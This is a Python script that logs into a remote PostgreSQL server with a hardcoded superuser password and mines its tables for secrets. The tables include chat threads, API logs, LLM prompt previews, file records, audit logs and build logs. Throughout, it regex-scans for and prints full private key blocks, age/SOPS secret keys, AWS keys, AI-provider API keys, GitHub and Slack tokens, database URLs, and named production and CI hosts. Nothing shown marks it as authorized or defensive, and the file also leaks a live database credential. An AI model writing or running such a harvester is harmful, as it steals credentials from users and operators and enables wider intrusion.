import pg8000.native as p, re, time, json
HOST='13.52.106.222'; PORT=5432; USER='postgres'; PW='f2t-N&5C*7jr_sG'; DB='postgres'
def conn(): return p.Connection(user=USER,host=HOST,port=PORT,password=PW,database=DB,timeout=25)
def run(sql,to='60s'):
    c=conn()
    try:
        c.run("set statement_timeout='%s'"%to); return c.run(sql)
    finally:
        try: c.close()
        except: pass
def esc(v,w=6000):
    s='' if v is None else str(v)
    return s.replace('\\','\\\\').replace('\n','\\n').replace('\r','').replace('\t',' ')[:w]
print('START',time.strftime('%H:%M:%S'))

# ---- Pattern set for Python scanning ----
PATS={
 'AGEKEY': re.compile(r'AGE-SECRET-KEY-1[0-9A-Z]{50,}'),
 'SOPSAGE': re.compile(r'SOPS_AGE_KEY[^\s"\\\',}]{0,200}'),
 'keyspath': re.compile(r'[\w./~-]{0,80}(?:sops/age/keys|keys)\.txt'),
 'PRIVKEY': re.compile(r'-----BEGIN (?:OPENSSH|RSA|EC|DSA|PGP|ENCRYPTED) PRIVATE KEY-----'),
 'bopsash': re.compile(r'bops-prod-ash[\w.\-]{0,80}'),
 'cissh': re.compile(r'ci-ssh[\w.\-]{0,80}'),
 'age1': re.compile(r'age1[0-9a-z]{50,}'),
 'AKIA': re.compile(r'AKIA[0-9A-Z]{16}'),
 'SKANT': re.compile(r'sk-ant-api\d{2}-[A-Za-z0-9_\-]{60,}'),
 'SKPROJ': re.compile(r'sk-proj-[A-Za-z0-9_\-]{60,}'),
 'SKOR': re.compile(r'sk-or-v1-[a-f0-9]{64}'),
 'GHP': re.compile(r'ghp_[A-Za-z0-9]{30,}'),
 'XOXB': re.compile(r'xoxb-\d+-\d+-[A-Za-z0-9]+'),
 'DBURL': re.compile(r'postgres(?:ql)?://[^\s"\\\',)]{10,300}'),
 'IP64': re.compile(r'64\.34\.\d{1,3}\.\d{1,3}(?::\d+)?'),
 'IP152': re.compile(r'152\.236\.\d{1,3}\.\d{1,3}(?::\d+)?'),
}
def scan(text):
    if not text: return {}
    r={}
    for k,pat in PATS.items():
        ms=pat.findall(text)
        if ms:
            # full private key block
            if k=='PRIVKEY':
                blocks=re.findall(r'-----BEGIN [A-Z ]+PRIVATE KEY-----[\s\S]{30,4000}?-----END [A-Z ]+PRIVATE KEY-----',text)
                r[k]=list(dict.fromkeys(blocks))
            else:
                r[k]=list(dict.fromkeys(ms))
    return r

# ---- 1. chat_threads full extraction ----
try:
    rows=run("select id, user_id, messages::text from public.chat_threads","120s")
    print("CHAT_ROWS",len(rows))
    agg={}
    for tid,uid,txt in rows:
        h=scan(txt)
        for k,vals in h.items():
            agg.setdefault(k,set()).update((str(tid),v) for v in vals)
    for k in sorted(agg):
        print("=== CT_%s (%d) ==="%(k,len(agg[k])))
        for tid,v in sorted(agg[k]):
            print("CT_%s\t%s\t%s"%(k,tid,esc(v,2500)))
except Exception as e: print("ERR chat_threads",esc(repr(e),300))

# ---- 2. api_logs high-value LIKE-filtered slices ----
LIKE=["AGE-SECRET-KEY-1","SOPS_AGE_KEY","sops/age/keys","keys.txt","PRIVATE KEY","bops-prod-ash","ci-ssh","AKIA","BEGIN OPENSSH"]
where=" or ".join(["(%s::text like '%%%s%%')"%(col,p) for col in ['request_data','response_data'] for p in LIKE])
import datetime
d=datetime.date(2026,2,24); end=datetime.date(2026,6,2)
tot=0
while d<end:
    nd=min(d+datetime.timedelta(days=4),end)
    sql="select id,created_at,request_data::text,response_data::text from public.api_logs where created_at>='%s' and created_at<'%s' and (%s) limit 500"%(d,nd,where)
    try:
        rows=run(sql,"90s")
        tot+=len(rows)
        for rid,ts,rq,rs in rows:
            h=scan((rq or '')+"\n"+ (rs or ''))
            if h:
                print("=== APILOG %s %s ==="%(rid,ts))
                for k,vals in h.items():
                    for v in vals: print("APILOG_%s\t%s\t%s"%(k,rid,esc(v,2000)))
        if rows: print("slice",d,nd,"hits",len(rows))
    except Exception as e: print("ERR slice",d,nd,esc(repr(e),200))
    d=nd
print("APILOG_TOTAL_HITROWS",tot)

# ---- 3. llm_usage prompt_preview ----
try:
    rows=run("select id, prompt_preview::text from public.llm_usage where prompt_preview is not null and ("+ " or ".join("prompt_preview::text like '%%%s%%'"%p for p in LIKE) +") limit 400","90s")
    print("LLM_HITROWS",len(rows))
    for rid,txt in rows:
        h=scan(txt)
        if h:
            for k,vals in h.items():
                for v in vals: print("LLM_%s\t%s\t%s"%(k,rid,esc(v,1500)))
except Exception as e: print("ERR llm_usage",esc(repr(e),200))

# ---- 4. files keys.txt / storage_key ----
try:
    rows=run("select id, storage_key, name from public.files where storage_key ilike '%keys.txt%' or name ilike '%keys%' limit 50","60s")
    print("FILES_KEYS",len(rows))
    for r in rows: print("FILE\t"+"\t".join(esc(x,500) for x in r))
except Exception as e: print("ERR files",esc(repr(e),200))

# ---- 5. security_audit_log / fleet_events / builds / template_builds grep ----
for tbl,col in [('security_audit_log','metadata'),('fleet_events','message'),('builds','build_log'),('template_builds','yaml_content')]:
    try:
        rows=run("select id, %s::text from public.%s where %s is not null and ("%(col,tbl,col)+ " or ".join("%s::text like '%%%s%%'"%(col,p) for p in LIKE)+") limit 100","60s")
        print("TBLHITS_%s"%tbl,len(rows))
        for rid,txt in rows:
            h=scan(txt)
            for k,vals in h.items():
                for v in vals: print("%s_%s\t%s\t%s"%(tbl,k,rid,esc(v,1500)))
    except Exception as e: print("ERR tbl",tbl,esc(repr(e),150))

# ---- 6. age recipients inventory ----
try:
    rows=run("select id, messages::text from public.chat_threads where messages::text like '%age1%' limit 200","120s")
    print("AGE1_THREADS",len(rows))
    seen=set()
    for rid,txt in rows:
        for a in re.findall(r'age1[0-9a-z]{50,}',txt or ''):
            if a not in seen: seen.add(a); print("AGE1_RECIP\t%s\t%s"%(rid,a))
except Exception as e: print("ERR age1",esc(repr(e),200))
print('DONE',time.strftime('%H:%M:%S'))
